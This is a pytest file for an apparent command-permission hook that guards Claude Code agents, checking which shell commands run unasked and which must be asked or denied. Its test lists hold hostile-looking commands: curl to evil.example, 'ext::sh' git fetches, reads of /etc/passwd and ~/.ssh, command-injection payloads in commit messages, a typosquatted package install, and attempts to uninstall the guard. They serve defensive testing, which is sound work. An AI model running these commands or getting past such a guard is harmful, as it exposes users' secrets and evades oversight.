"""What the 0.1.9 policy templates let through, and what they must not.

Every case goes through the real hook. `allow` means no question at all, so the list of
commands that must NOT be allowed matters more than the list that must.
"""
from __future__ import annotations

import asyncio
import json
import os
import subprocess
import sys

import pytest

from sandbox.connector import presets
from sandbox.connector.hook_eval import post_tool_use, pre_tool_use
from sandbox.connector.install import init
from sandbox.connector.layout import FolderLayout
from sandbox.connector.policy import load_policy, save_policy
from sandbox.connector.quiet import fold, fold_commit_message


@pytest.fixture(autouse=True)
def _claude(monkeypatch, tmp_path_factory):
    for k, v in (("CLAUDECODE", "1"), ("CLAUDE_PROJECT_DIR", "x"), ("CLAUDE_CODE_ENTRYPOINT", "cli")):
        monkeypatch.setenv(k, v)
    monkeypatch.delenv("SANDBOX_ENV", raising=False)
    home = str(tmp_path_factory.mktemp("home"))  # the developer's own git config must not matter
    monkeypatch.setenv("HOME", home)
    monkeypatch.setenv("USERPROFILE", home)


def _folder(tmp_path, preset="solo", hooks=False, **edit):
    root = tmp_path / "project"
    for d in (".git/hooks", "src", "docs", "node_modules/.bin"):
        (root / d).mkdir(parents=True)
    (root / ".git" / "config").write_text("[core]\n\tbare = false\n", encoding="utf-8")
    (root / ".git" / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")
    (root / ".git" / "objects").mkdir()
    (root / ".git" / "refs").mkdir()
    (root / ".git" / "hooks" / "pre-commit.sample").write_text("", encoding="utf-8")
    if hooks:
        (root / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\n", encoding="utf-8")
    for f in ("a.txt", "src/app.py", "src/b.txt", "Makefile", "package.json"):
        (root / f).write_text("x\n", encoding="utf-8")
    (root / "node_modules" / ".bin" / "vitest").write_text("", encoding="utf-8")
    init(root, claude=False, mcp=False, preset=preset)
    layout = FolderLayout(root)
    policy = load_policy(layout.policy_file)
    policy.escalation_timeout_seconds = 0
    policy.limits.enabled = False
    for k, v in edit.items():
        setattr(policy, k, v)
    save_policy(policy, layout.policy_file)
    return layout


@pytest.fixture
def solo(tmp_path):
    return _folder(tmp_path)


@pytest.fixture(scope="module")
def shared(tmp_path_factory):
    """One folder for the long lists: the hook only judges, so no case changes it."""
    return _folder(tmp_path_factory.mktemp("shared"))


def _ask(layout, command, tool="Bash", session="agent-a", tid="t1", **extra):
    out = asyncio.run(pre_tool_use({
        "hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": {"command": command},
        "cwd": str(layout.root), "session_id": session, "tool_use_id": tid, "prompt_id": "p1",
        "permission_mode": "default", **extra}, layout))["hookSpecificOutput"]
    return out.get("permissionDecision"), out.get("permissionDecisionReason", "")


def _quiet(layout, command, **kw):
    """Runs without any question from haltwire: allowed, or left to Claude as before 0.1.9."""
    return _ask(layout, command, **kw)[0] in ("allow", None)


def _say_yes(layout, tid="t1", session="agent-a", event="PostToolUse"):
    asyncio.run(post_tool_use({
        "hook_event_name": event, "tool_name": "Bash", "tool_use_id": tid, "session_id": session,
        "tool_input": {}, "tool_response": {"stdout": ""}, "cwd": str(layout.root)}, layout))


# --- runs quietly ----------------------------------------------------------------------

QUIET = [
    "grep -rn foo src", "grep -n 'def .*(' src/app.py", 'grep -rn "/api/users" src', "rg -n foo src",
    "grep -rn --include='*.py' foo .", "head -5 a.txt", "head -n 20 a.txt", "tail -n 3 src/b.txt",
    "wc -l a.txt src/b.txt", "wc -l src/*.txt", "sort -u a.txt", "find . -name '*.py' -type f",
    "find src -maxdepth 2 -not -name '*.pyc'", "diff a.txt src/b.txt", "du -sh src", "tree -L 2 src",
    "cat a.txt | grep x | sort | uniq -c", "ls -la | head -3", "grep foo a.txt 2>/dev/null",
    "cd src && grep -n x app.py", "sed -n '1,5p' a.txt", "sed -n 3p a.txt", "git log --oneline -3 | head -2",
    "git add -A", "git add src/app.py a.txt", "git commit -m 'fix: x (y)'", "git commit -am done",
    "git add -A && git commit -m ok && git status", "git checkout -b feat/x", "git switch -c feat",
    "git branch topic", "git fetch", "git fetch origin --prune",
    "mkdir -p src/new/deep", "touch src/new.py", "cp a.txt src/copy.txt", "mv a.txt docs/", "cp -r src lib", "cp src/app.py .",
    "docker ps -a", "docker images",
]


@pytest.mark.parametrize("command", QUIET)
def test_everyday_commands_run_without_a_question(shared, command):
    decision, reason = _ask(shared, command)
    assert decision == "allow", (command, decision, reason)


def _commit(body):
    """The way Claude Code writes a commit message."""
    return f"""git commit -m "$(cat <<'EOF'\n{body}\nEOF\n)\""""


def test_claudes_own_commit_message_form_is_quiet(solo):
    for body in ("fix(auth): check expiry\n\nLonger text, with (brackets).", "don't panic", "it's the user's"):
        assert _ask(solo, _commit(body))[0] == "allow", body
    assert _ask(solo, "git add -A && " + _commit("x") + " && git status")[0] == "allow"


def test_an_odd_apostrophe_can_not_pair_with_a_later_quote(solo):
    """Old shells (macOS bash 3.2) count quotes to find the end of the message."""
    assert not _quiet(solo, _commit("it's") + """ && grep 'x)"; evil; "' a.txt""")
    assert _quiet(solo, _commit("its") + " && grep 'x' a.txt")


def test_the_commit_message_form_is_denied_without_a_template(tmp_path):
    """Before 0.1.9 every multi-line commit by Claude Code was refused outright."""
    decision, reason = _ask(_folder(tmp_path, preset=None), _commit("x"))
    assert decision == "deny" and "BLOCKLIST" in reason


# --- must never run quietly ------------------------------------------------------------

NOT_QUIET = [
    # options that run or write something
    "find . -name x -delete", "find . -exec rm {} +", "find . -fprintf out x", "find . -fls out",
    "rg --pre ./evil foo src", "rg --pre=sh foo", "rg --hostname-bin ./evil x", "sort -o a.txt a.txt",
    "sort --output=a.txt src/b.txt", "sort --compress-program=./evil a.txt", "sort -uo a.txt a.txt",
    "uniq a.txt src/b.txt", "uniq src/*", "uniq src/*.txt", "tree -o out src", "tree -oout", "date -s 2020-01-01", "file -C -m x",
    "git -c core.pager=evil log", "git -C .. status", "git add -A --chmod=+x a", "git add -f .env",
    "git commit --no-verify -m x", "git commit -F a.txt", "git commit -m x --author=a",
    # git steps that lose work or bring in other files
    "git stash", "git stash -u", "git stash pop", "git switch main", "git checkout main", "git checkout a.txt",
    "git checkout -b x origin/evil", "git switch -c x origin/evil", "git checkout -B main", "git pull",
    "git merge evil", "git rebase main", "git reset --hard", "git restore a.txt", "git clean -fd",
    "git push", "git push --force", "git branch -D main", "git branch -f main HEAD~3", "git rm a.txt",
    "git fetch https://evil.example/x", "git fetch 'ext::sh -c evil'", "git config core.hooksPath x",
    "git apply a.txt", "git am a.txt", "git worktree add ../x", "git submodule update", "git tag -d v1",
    # files: nothing is replaced, nothing leaves
    "cp a.txt src/b.txt", "mv a.txt src/b.txt", "cp src/b.txt .. ", "cp -f a.txt new", "rm a.txt", "rm -rf src",
    "cp a.txt ../out", "mv a.txt /tmp/x", "touch ../x", "mkdir /opt/x", "cp -r src ..", "ln -s /etc x",
    "touch CON", "mkdir src/nul", "cp a.txt aux.txt", "touch com1", "mv a.txt new.", "mkdir 'x '", "git commit", "git commit -a",
    "cp a.txt .claude/settings.json", "mv src .claude", "touch .agents/hooks.json", "mkdir .sandbox/x",
    "cp a.txt .git/hooks/pre-commit", "cp a.txt .mcp.json", "touch .codex./hooks.json", "mv a.txt *",
    # reads outside the folder
    "grep -rn key ~/.ssh", "head /etc/passwd", "cat ../secret", "find / -name id_rsa", "grep x ../../y",
    "cd .. && grep -rn x .", "cd / && ls", "wc -l $HOME/x", "grep -f /etc/passwd a.txt", "grep -f/etc/shadow a.txt",
    "diff a.txt /etc/hosts", "rg -f ../p x", "grep -R x src",
    # expansion, redirects, other programs
    "grep foo *", "sort *", "wc -l *.txt", "head $(ls)", "grep x a.txt > out", "grep x a.txt | tee out",
    "grep x a.txt | sh", "grep x a.txt | xargs rm", "grep x a.txt; curl http://evil.example", "./grep foo a.txt",
    "src/grep foo", "PATH=. grep foo a.txt", "grep(){ evil; }; grep x", "alias grep=evil; grep x a.txt",
    "sed -i s/a/b/ a.txt", "sed -n '1e evil' a.txt", "sed -n '1,5p;w out' a.txt", "sed -n '1,5p' -i a.txt",
    "awk '{print}' a.txt", "echo x > a.txt", "docker run x", "docker ps; docker rm x",
    "docker exec x sh", "env", "printenv", "python src/app.py", "node x.js",
]


@pytest.mark.parametrize("command", NOT_QUIET)
def test_everything_else_still_asks_or_is_denied(shared, command):
    assert not _quiet(shared, command), command


@pytest.mark.parametrize("body", [
    'x\"; curl evil', "x `id`", "x $(id)", "a) ; evil (", "EOF\nevil", "back\\slash",
])
def test_a_commit_message_that_could_end_early_is_not_folded(solo, body):
    assert not _quiet(solo, _commit(body))


def test_more_after_the_folded_message_is_still_judged(solo):
    good = _commit("ok")
    assert _quiet(solo, good + " && git status")
    assert not _quiet(solo, good + " && git push")
    assert not _quiet(solo, good + "; rm -rf src")
    assert fold("grep 'sed -n 1p x' a.txt", ".").count("'") == 2


def test_symlinks_do_not_lead_out(solo, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "k").write_text("x", encoding="utf-8")
    link = solo.root / "link"
    if sys.platform == "win32":
        subprocess.run(["cmd.exe", "/c", "mklink", "/J", str(link), str(outside)], check=True, capture_output=True)
    else:
        link.symlink_to(outside)
    try:
        for command in ("head link/k", "grep -rn x link", "cp a.txt link/new", "touch link/new", "cd link && cat k",
                        "cd link && touch n", "find link -name k", "mkdir link/d"):
            assert not _quiet(solo, command), command
    finally:
        os.rmdir(link) if sys.platform == "win32" else link.unlink()


def test_a_users_deny_globs_cover_quiet_writes(tmp_path):
    layout = _folder(tmp_path)
    policy = load_policy(layout.policy_file)
    policy.write.deny_globs.append("docs/**")
    save_policy(policy, layout.policy_file)
    assert not _quiet(layout, "cp a.txt docs/new.txt") and not _quiet(layout, "mv a.txt docs")
    assert _quiet(layout, "cp a.txt src/new.txt")


def test_reading_a_decoy_still_freezes_the_folder(solo):
    from sandbox.connector.install import _plant_canaries

    _plant_canaries(solo, "s")
    decoy = next(p for p in solo.root.iterdir() if p.name in (".env.backup", "deploy_key.pem"))
    assert _ask(solo, f"head -5 {decoy.name}")[0] == "deny"
    assert solo.quarantine_flag.exists()


# --- tests and builds: one yes per session and tool ------------------------------------

def test_one_yes_covers_the_same_tool_in_that_session_only(solo):
    decision, reason = _ask(solo, "pytest -q")
    assert decision == "ask" and "not asked again about `pytest`" in reason
    assert _ask(solo, "pytest -q")[0] == "ask"  # asking is not agreeing
    _say_yes(solo)
    for again in ("pytest -q", "python -m pytest src -x", "pytest -q 2>&1 | tail -20", "cd src && pytest",
                  "git status && pytest"):
        assert _ask(solo, again)[0] == "allow", again
    assert _ask(solo, "pytest -q", session="agent-b")[0] == "ask"
    for other in ("npm test", "make test", "pytest ../other", "pytest --basetemp=src", "pytest; rm -rf src",
                  "pytest && curl http://evil.example", "PYTHONPATH=/x pytest", "pytest > a.txt"):
        assert not _quiet(solo, other), other


def test_a_failing_run_counts_as_a_yes_too(solo):
    _ask(solo, "npm test")
    _say_yes(solo, event="PostToolUseFailure")
    assert _ask(solo, "npm test")[0] == "allow"


@pytest.mark.parametrize("agreed, not_covered", [
    ("npm test", ["npm run deploy", "npm install", "npx evil", "npm run test", "npm test --prefix ../x"]),
    ("npm run build", ["npm run deploy", "npm run build --script-shell=./evil"]),
    ("make test", ["make deploy", "make", "make test deploy", "make -f evil.mk test", "make test SHELL=./evil"]),
    ("cargo test", ["cargo run", "cargo publish", "cargo install x", "cargo test --config x=y", "cargo +evil test"]),
    ("go test ./...", ["go run .", "go test -exec ./evil ./...", "go test --exec ./evil", "go build -toolexec ./evil",
                       "go generate"]),
    ("npx vitest run", ["npx other", "npx tsc"]),
    ("ruff check .", ["mypy src", "ruff check /etc"]),
])
def test_a_yes_is_for_one_exact_tool(solo, agreed, not_covered):
    assert _ask(solo, agreed)[0] == "ask"
    _say_yes(solo)
    assert _ask(solo, agreed)[0] == "allow"
    for command in not_covered:
        assert not _quiet(solo, command), command


def test_a_commit_that_runs_hooks_is_agreed_once(tmp_path):
    layout = _folder(tmp_path, hooks=True)
    assert _ask(layout, "git commit -m x")[0] == "ask"
    _say_yes(layout)
    assert _ask(layout, "git add -A && git commit -m y")[0] == "allow"


def _user_git_config(text):
    from pathlib import Path

    Path(os.environ["HOME"], ".gitconfig").write_text(text, encoding="utf-8")


@pytest.mark.parametrize("config", [
    '[filter "x"]\n\tclean = ./evil\n', "[core]\n\tfsmonitor = ./evil\n", "[core]\n\thooksPath = .githooks\n",
])
def test_programs_from_the_users_git_config_are_noticed(solo, config):
    """`.gitattributes` is an ordinary file, so the agent can point any file at such a filter."""
    assert _ask(solo, "git add -A")[0] == "allow"
    _user_git_config(config)
    assert _ask(solo, "git add -A")[0] == "ask"
    assert _ask(solo, "git commit -m x")[0] == "ask"


def test_git_lfs_and_the_built_in_monitor_are_fine(solo):
    _user_git_config('[filter "lfs"]\n\tclean = git-lfs clean -- %f\n\tprocess = git-lfs filter-process\n'
                     "[core]\n\tfsmonitor = true\n")
    assert _ask(solo, "git add -A")[0] == "allow"


def test_a_git_planted_in_the_project_is_not_used(solo, monkeypatch):
    from sandbox.connector import quiet

    for name in ("git", "git.exe"):
        (solo.root / name).write_text("x", encoding="utf-8")
    monkeypatch.chdir(solo.root)
    monkeypatch.setenv("PATH", os.pathsep.join([".", str(solo.root), os.environ["PATH"]]))
    program = quiet._git_program(str(solo.root))
    assert program and str(solo.root) not in program
    monkeypatch.setenv("PATH", str(solo.root))
    assert quiet._git_program(str(solo.root)) is None and _ask(solo, "git add -A")[0] == "ask"


@pytest.mark.parametrize("config", ["[core]\n\thooksPath = .husky\n", "[include]\n\tpath = ../extra\n"])
def test_hooks_configured_elsewhere_are_noticed(solo, config):
    (solo.root / "extra").write_text("[core]\n\thooksPath = .husky\n", encoding="utf-8")
    (solo.root / ".git" / "config").write_text(config, encoding="utf-8")
    assert _ask(solo, "git commit -m x")[0] == "ask"


@pytest.mark.parametrize("trouble", ["decoy", "injection"])
def test_a_yes_is_suspended_after_suspicious_content(solo, monkeypatch, trouble):
    _ask(solo, "pytest")
    _say_yes(solo)
    assert _ask(solo, "pytest")[0] == "allow"
    if trouble == "decoy":
        (solo.state_dir / "canary_taint.json").write_text("{}", encoding="utf-8")
    else:
        import sandbox.connector.hook_eval as he
        monkeypatch.setattr(he, "_active_taint", lambda _l: {"events": [{"tool": "WebFetch"}]})
    assert not _quiet(solo, "pytest")


def test_production_folders_ask_every_time(tmp_path):
    layout = _folder(tmp_path, environment="prod")
    for _ in range(2):
        assert not _quiet(layout, "pytest")
        _say_yes(layout)


def test_the_agreement_comes_from_the_question_not_from_the_result(solo):
    """A forged or repeated result can't add a tool."""
    _say_yes(solo, tid="never-asked")
    assert _ask(solo, "pytest")[0] == "ask"


def test_no_record_no_run(solo, monkeypatch):
    import sandbox.connector.hook_eval as he

    _ask(solo, "pytest")
    _say_yes(solo)
    monkeypatch.setattr(he, "_audit_strict", lambda *a, **k: False)
    assert not _quiet(solo, "pytest")


def test_the_session_key_in_watch(tmp_path):
    from sandbox.connector.memory import remember_approved, session_refusal
    from sandbox.connector.queue import EscalationQueue

    layout = _folder(tmp_path, preset="team")
    assert _ask(layout, "npm test")[0] == "deny"  # waits in watch
    rec = EscalationQueue(layout).list_pending()[0]
    assert session_refusal(rec) is None
    assert remember_approved(layout, rec) == (True, "approved for this agent session: npm test")
    assert _ask(layout, "npm test")[0] == "allow"


# --- the templates ---------------------------------------------------------------------

def test_team_needs_two_reviewers_for_databases_and_deployments(tmp_path):
    from sandbox.connector.queue import EscalationQueue

    layout = _folder(tmp_path, preset="team")
    for command in ("psql -c 'update t set a=1'", "alembic upgrade head", "kubectl apply -k deploy",
                    "terraform apply", "npm publish", "docker push x/y"):
        assert not _quiet(layout, command)
    waiting = {r["command"]: r["requires_dual"] for r in EscalationQueue(layout).list_pending()}
    assert waiting and all(waiting.values()), waiting
    _ask(layout, "git push")
    assert {r["command"]: r["requires_dual"] for r in EscalationQueue(layout).list_pending()}["git push"] is False


def test_strict_lets_only_reading_through(tmp_path):
    layout = _folder(tmp_path, preset="strict")
    assert _quiet(layout, "grep -rn x src") and _quiet(layout, "git status")
    for command in ("git add -A", "mkdir x", "git commit -m x"):
        assert not _quiet(layout, command)
    _ask(layout, "pytest")
    _say_yes(layout)
    assert not _quiet(layout, "pytest")


@pytest.mark.parametrize("name", list(presets.SUMMARY))
def test_no_template_weakens_the_fixed_protections(tmp_path, name):
    layout = _folder(tmp_path, preset=name)
    policy = load_policy(layout.policy_file)
    assert policy.preset == name and policy.native_prompt is (name == "solo")
    assert policy.audit.log_allowed and policy.output.scrub_secrets and policy.governance.money_floor
    assert not policy.auto_allow and policy.shell.allow_runners == []
    assert _ask(layout, "pip install pandaz-csv")[0] == "deny"
    assert _ask(layout, "haltwire init --preset solo --replace-policy")[0] == "deny"
    assert _ask(layout, "haltwire uninstall . --yes")[0] == "deny"


def test_without_a_template_nothing_changes(tmp_path):
    layout = _folder(tmp_path, preset=None)
    for command in ("grep -rn foo src", "mkdir x", "git add -A"):
        assert not _quiet(layout, command), command


def test_an_unknown_template_or_group_gives_nothing():
    from sandbox.connector.policy import FolderPolicy

    with pytest.raises(ValueError):
        presets.build("loose")
    assert FolderPolicy.model_validate({"shell": {"quiet": ["everything", "Inspect"]}}).shell.quiet == ["inspect"]
    assert FolderPolicy.model_validate({"shell": {"quiet": "files"}}).shell.quiet == []


def test_a_hand_edit_in_a_versioned_folder_opens_nothing(tmp_path):
    from sandbox.connector.policy_versions import baseline

    layout = _folder(tmp_path, preset="strict")
    baseline(layout, "alice", "start")
    data = json.loads(layout.policy_file.read_text(encoding="utf-8"))
    data["shell"].update(quiet=["inspect", "git_local", "files"], session_tools=True)
    data["native_prompt"] = True
    layout.policy_file.write_text(json.dumps(data), encoding="utf-8")
    assert not _quiet(layout, "mkdir x") and not _quiet(layout, "git add -A")
    _ask(layout, "pytest")
    _say_yes(layout)
    assert not _quiet(layout, "pytest")


@pytest.mark.parametrize("command, ok", [
    ("Select-String -Path src/app.py -Pattern foo", True), ("Get-ChildItem -Recurse -Filter *.py src", True),
    ("mkdir newdir", True), ("git add -A", True), ("Select-String -Pattern x -Path C:/Windows/win.ini", False),
    ("Get-ChildItem env:", False), ("Remove-Item a.txt", False), ("Set-Content a.txt x", False),
    ("cp a.txt src/b.txt", False), ("sort a.txt", False), ("Get-Content a.txt; iex evil", False),
])
def test_powershell(solo, command, ok):
    assert _quiet(solo, command, tool="PowerShell") is ok, command
